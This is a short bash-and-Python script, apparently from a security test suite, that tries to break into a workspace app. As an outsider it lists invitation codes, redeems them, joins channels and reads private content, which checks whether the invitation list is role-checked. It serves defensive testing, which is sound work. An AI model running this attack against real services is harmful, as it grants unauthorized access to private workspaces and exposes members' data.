#!/usr/bin/env bash
# ATTACK: read a workspace's invitation codes as a stranger and redeem them.
# RULE:   only admins and owners list invitations; a code is the key to an invite_only workspace.
# WHY IT MAY WORK: if the invitation list is not role-checked, anyone can copy a code and accept
#         it, becoming a real member. Everything members may read then follows.
# HOW:    for each workspace slug we can find, GET its invitations, POST /api/invitations/{code}/accept
#         for every code, then read everything the new membership opens.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
attack <<'PY'
from _lib import *
t, me = outsider()
scout(t)
for s in sorted(KNOWN["slugs"]):
    if not alive(): break
    get(f"/api/workspaces/{s}/invitations", t)
got = False
for code in sorted(KNOWN["codes"]):
    if not alive(): break
    if 200 <= post(f"/api/invitations/{code}/accept", t).status < 300:
        got = True
if got:
    read_all_as(t)
    for cid in channel_ids():
        if not alive(): break
        if 200 <= post(f"/api/channels/{cid}/join", t).status < 300:
            read_channel(cid, t)
PY
